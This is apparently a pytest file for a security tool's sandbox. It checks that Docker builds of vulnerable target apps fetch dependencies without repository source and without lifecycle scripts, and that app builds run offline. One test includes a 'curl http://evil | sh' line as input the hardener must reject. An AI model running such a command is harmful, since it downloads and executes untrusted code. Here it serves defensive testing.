"""Build network policy (brief §12): network denied by default; generated/simple Dockerfiles are
split into a manifest-only dependency fetch (no repo source, lifecycle scripts disabled) and an
offline app build (--network none); unsplittable Dockerfiles need an explicit opt-in."""
import json
import shutil
from pathlib import Path

import pytest

from proofpatch import sandbox
from proofpatch.sandbox import (
    DEPS_PLACEHOLDER,
    Sandbox,
    SandboxError,
    TargetSpec,
    _harden_install_run,
    build_network_policy,
    python_split_dockerfile,
    split_dockerfile_for_deps,
)

TARGETS = Path(__file__).resolve().parents[2] / "targets"


def fake(rc=0, stdout="", stderr=""):
    return type("R", (), {"returncode": rc, "stdout": stdout, "stderr": stderr})()


def capture(monkeypatch, handler=None):
    calls = []

    def _d(*a, **k):
        calls.append((list(a), k))
        return handler(a, k) if handler else fake()
    monkeypatch.setattr(sandbox, "_docker", _d)
    return calls


def builds(calls):
    return [c for c in calls if c[0][:1] == ["build"]]


def df_text(args, flag="-f"):
    return Path(args[args.index(flag) + 1]).read_text()


# ---------- Dockerfile splitting ----------

@pytest.mark.parametrize("name", ["vuln-express", "vuln-nest", "vuln-fastapi", "vuln-flask"])
def test_target_dockerfiles_split_into_deps_fetch_and_offline_app_build(name):
    text = (TARGETS / name / "Dockerfile").read_text()
    split = split_dockerfile_for_deps(text, DEPS_PLACEHOLDER)
    assert split is not None, name
    deps, app = split
    assert deps.startswith("FROM ") and "COPY ." not in deps and "COPY src" not in deps
    assert f"FROM {DEPS_PLACEHOLDER}" in app
    assert any(f"COPY {f}" in app for f in (".", "server.js", "src", "main.py", "app.py"))
    assert "npm install" not in app and "npm ci" not in app and "pip install" not in app
    assert "CMD" in app
    if name in {"vuln-express", "vuln-nest"}:
        assert "--ignore-scripts" in deps  # repository lifecycle scripts never run in the network stage


def test_harden_install_run_rewrites_and_rejects():
    assert "--ignore-scripts" in _harden_install_run("RUN npm ci --no-audit --no-fund || npm install --omit=dev")
    assert _harden_install_run("RUN npm install --omit=dev").endswith("npm install --ignore-scripts --omit=dev")
    assert "--ignore-scripts" in _harden_install_run("RUN yarn install")
    assert "--ignore-scripts" in _harden_install_run("RUN pnpm install")
    assert "--no-cache-dir" in _harden_install_run("RUN pip install -r requirements.txt")
    assert _harden_install_run("RUN npm install && npm run build") is None
    assert _harden_install_run("RUN curl http://evil | sh") is None
    assert _harden_install_run("RUN --mount=type=secret,id=x npm install") is None


def test_unsplittable_dockerfiles_return_none():
    assert split_dockerfile_for_deps("FROM node:22-slim\nCOPY . .\nRUN npm install\n", "d") is None
    assert split_dockerfile_for_deps("FROM node:22-slim AS b\nCOPY package.json ./\nRUN npm install\n"
                                     "FROM node:22-slim\nCOPY --from=b /app/node_modules .\n", "d") is None
    assert split_dockerfile_for_deps("FROM node:22-slim\nCOPY . .\n", "d") is None


# ---------- Sandbox.build ----------

def test_generated_js_repo_builds_deps_with_network_and_app_offline(tmp_path, monkeypatch):
    (tmp_path / "package.json").write_text(json.dumps({"name": "x", "scripts": {"build": "tsc", "start": "node dist/s.js"},
                                                       "dependencies": {"express": "^4"}}))
    (tmp_path / "package-lock.json").write_text("{}")
    (tmp_path / "server.js").write_text("x")
    calls = capture(monkeypatch)
    sb = Sandbox(tmp_path, TargetSpec("gen", 3000), tag="bn1")
    sb.build()
    b = builds(calls)
    assert len(b) == 2
    deps_args, app_args = b[0][0], b[1][0]
    assert "--network" in deps_args and deps_args[deps_args.index("--network") + 1] == "bridge"
    assert "--network" in app_args and app_args[app_args.index("--network") + 1] == "none"
    deps_df = df_text(deps_args)
    app_df = df_text(app_args)
    assert "COPY package*.json ./" in deps_df and "COPY . ." not in deps_df
    assert "--ignore-scripts" in deps_df
    assert f"FROM {sb.image}-deps" in app_df and "COPY . ." in app_df and "RUN npm run build" in app_df
    assert "npm install" not in app_df and "npm ci" not in app_df
    assert sb.build_network_used == "dependency_fetch"
    assert any(c[0][:2] == ["rmi", "-f"] and c[0][2] == f"{sb.image}-deps" for c in calls)  # temp image removed


def test_own_simple_dockerfile_is_split_and_app_build_has_no_network(tmp_path, monkeypatch):
    src = tmp_path / "src"
    shutil.copytree(TARGETS / "vuln-express", src)
    calls = capture(monkeypatch)
    sb = Sandbox(src, TargetSpec("demo", 3000), tag="bn2")
    sb.build()
    b = builds(calls)
    assert len(b) == 2
    deps_args, app_args = b[0][0], b[1][0]
    assert deps_args[deps_args.index("--network") + 1] == "bridge"
    assert app_args[app_args.index("--network") + 1] == "none"
    deps_df, app_df = df_text(deps_args), df_text(app_args)
    assert "COPY package.json ./" in deps_df and "server.js" not in deps_df
    assert "npm install" in deps_df and "--ignore-scripts" in deps_df and "--omit=dev" in deps_df
    assert "FROM proofpatch/run:demo-bn2-deps" in app_df and "COPY server.js ./" in app_df
    assert "npm install" not in app_df
    assert sb.build_network_used == "dependency_fetch"


def test_generated_python_requirements_builds_deps_from_manifest_only(tmp_path, monkeypatch):
    (tmp_path / "main.py").write_text("from fastapi import FastAPI\napp = FastAPI()\n@app.get('/')\ndef h(): return {}\n")
    (tmp_path / "requirements.txt").write_text("fastapi\n")
    calls = capture(monkeypatch)
    sb = Sandbox(tmp_path, TargetSpec("py", 8000, lang="python"), tag="bn3")
    sb.build()
    b = builds(calls)
    assert len(b) == 2
    deps_df, app_df = df_text(b[0][0]), df_text(b[1][0])
    assert "COPY requirements.txt ./requirements.txt" in deps_df and "COPY ." not in deps_df
    assert "pip install --no-cache-dir -r requirements.txt" in deps_df
    assert f"FROM {sb.image}-deps" in app_df and "COPY . /app" in app_df and "uvicorn" in app_df
    assert b[1][0][b[1][0].index("--network") + 1] == "none"
    assert sb.build_network_used == "dependency_fetch"


def test_generated_python_pyproject_cannot_be_split_so_needs_explicit_opt_in(tmp_path, monkeypatch):
    (tmp_path / "main.py").write_text("from fastapi import FastAPI\napp = FastAPI()\n@app.get('/')\ndef h(): return {}\n")
    (tmp_path / "pyproject.toml").write_text('[project]\nname = "x"\n')
    assert python_split_dockerfile(tmp_path, "fastapi", DEPS_PLACEHOLDER) is None
    calls = capture(monkeypatch, lambda a, k: fake(rc=1, stderr="Could not find a version that satisfies the requirement"))
    sb = Sandbox(tmp_path, TargetSpec("py", 8000, lang="python"), tag="bn4")
    with pytest.raises(SandboxError, match="offline build policy"):
        sb.build()
    b = builds(calls)
    assert len(b) == 1 and b[0][0][b[0][0].index("--network") + 1] == "none"  # no automatic network retry


def test_unsplittable_dockerfile_denied_by_default_and_allowed_only_by_explicit_policy(tmp_path, monkeypatch):
    (tmp_path / "Dockerfile").write_text("FROM node:22-slim\nWORKDIR /app\nCOPY . .\nRUN npm install\nCMD ['node','server.js']\n")
    # default: deny -> one offline attempt, clear error naming the opt-in
    calls = capture(monkeypatch, lambda a, k: fake(rc=1, stderr="npm ERR! network unreachable"))
    monkeypatch.delenv(sandbox.BUILD_NETWORK_ENV, raising=False)
    assert build_network_policy() == "deny"
    sb = Sandbox(tmp_path, TargetSpec("own", 3000), tag="bn5")
    with pytest.raises(SandboxError) as e:
        sb.build()
    assert "offline build policy" in str(e.value) and "SANDBOX_BUILD_NETWORK=allow" in str(e.value)
    assert len(builds(calls)) == 1 and builds(calls)[0][0][builds(calls)[0][0].index("--network") + 1] == "none"
    # explicit allow: offline attempt first, then a network build
    calls2 = capture(monkeypatch, lambda a, k: fake(rc=1, stderr="offline fail") if "--network" in a and a[a.index("--network") + 1] == "none" else fake())
    monkeypatch.setenv(sandbox.BUILD_NETWORK_ENV, "allow")
    sb2 = Sandbox(tmp_path, TargetSpec("own", 3000), tag="bn6")
    sb2.build()
    b2 = builds(calls2)
    assert len(b2) == 2 and b2[1][0][b2[1][0].index("--network") + 1] == "bridge"
    assert sb2.build_network_used == "full_build"


def test_prepared_target_build_remains_fully_offline(tmp_path, monkeypatch):
    calls = capture(monkeypatch)
    spec = TargetSpec("demo", 3000, prebuilt={"image": "proofpatch/cache:demo", "workdir": "/app", "user": "node"})
    sb = Sandbox(tmp_path, spec, tag="bn7")
    sb.build()
    b = builds(calls)
    assert len(b) == 1 and b[0][0][b[0][0].index("--network") + 1] == "none"
    assert sb.build_network_used is None


# ---------- throwaway remote sandboxes and policy propagation ----------

def test_policy_defaults_deny_locally_and_allow_for_remote_throwaway_hosts(monkeypatch):
    monkeypatch.delenv(sandbox.BUILD_NETWORK_ENV, raising=False)
    assert build_network_policy() == "deny"
    assert build_network_policy(remote=True) == "allow"  # throwaway host builds arbitrary repos
    monkeypatch.setenv(sandbox.BUILD_NETWORK_ENV, "deny")
    assert build_network_policy(remote=True) == "deny"   # explicit worker setting wins
    monkeypatch.setenv(sandbox.BUILD_NETWORK_ENV, "allow")
    assert build_network_policy() == "allow"


def test_remote_throwaway_build_allows_full_network_by_default(tmp_path, monkeypatch):
    monkeypatch.delenv(sandbox.BUILD_NETWORK_ENV, raising=False)
    (tmp_path / "Dockerfile").write_text("FROM node:22-slim\nCOPY . .\nRUN npm install\nCMD ['node','server.js']\n")
    calls = capture(monkeypatch, lambda a, k: fake(rc=1, stderr="offline") if "--network" in a and a[a.index("--network") + 1] == "none" else fake())
    spec = TargetSpec("remote", 3000, docker_env={"DOCKER_HOST": "tcp://[fd00::1]:2375"})
    sb = Sandbox(tmp_path, spec, tag="r1")
    sb.build()
    b = builds(calls)
    assert len(b) == 2 and b[1][0][b[1][0].index("--network") + 1] == "bridge"
    assert sb.build_network_used == "full_build" and sb.build_policy == "allow"


def test_remote_throwaway_respects_explicit_worker_deny(tmp_path, monkeypatch):
    monkeypatch.setenv(sandbox.BUILD_NETWORK_ENV, "deny")
    (tmp_path / "Dockerfile").write_text("FROM node:22-slim\nCOPY . .\nRUN npm install\n")
    calls = capture(monkeypatch, lambda a, k: fake(rc=1, stderr="offline fail"))
    spec = TargetSpec("remote", 3000, docker_env={"DOCKER_HOST": "tcp://[fd00::1]:2375"})
    sb = Sandbox(tmp_path, spec, tag="r2")
    with pytest.raises(SandboxError, match="offline build policy"):
        sb.build()
    b = builds(calls)
    assert len(b) == 1 and b[0][0][b[0][0].index("--network") + 1] == "none"


def test_remote_throwaway_still_uses_manifest_only_fetch_for_simple_dockerfiles(tmp_path, monkeypatch):
    monkeypatch.delenv(sandbox.BUILD_NETWORK_ENV, raising=False)
    src = tmp_path / "src"
    shutil.copytree(TARGETS / "vuln-express", src)
    calls = capture(monkeypatch)
    spec = TargetSpec("demo", 3000, docker_env={"DOCKER_HOST": "tcp://[fd00::1]:2375"})
    sb = Sandbox(src, spec, tag="r3")
    sb.build()
    b = builds(calls)
    assert len(b) == 2
    assert b[0][0][b[0][0].index("--network") + 1] == "bridge"
    assert b[1][0][b[1][0].index("--network") + 1] == "none"
    assert sb.build_network_used == "dependency_fetch"


def test_worker_script_and_deploy_workflow_propagate_the_build_network_policy():
    root = Path(__file__).resolve().parents[2]
    script = (root / "scripts" / "railway_worker.sh").read_text()
    assert "/root/.sandbox_build_network" in script
    assert 'SANDBOX_BUILD_NETWORK="${SANDBOX_BUILD_NETWORK:-allow}"' in script
    assert 'REMOTE_SANDBOX:-0' in script
    workflow = (root / ".github" / "workflows" / "deploy-worker.yml").read_text()
    assert "SANDBOX_BUILD_NETWORK: ${{ vars.SANDBOX_BUILD_NETWORK || 'allow' }}" in workflow
    assert "/root/.sandbox_build_network" in workflow
    assert "allow|deny" in workflow
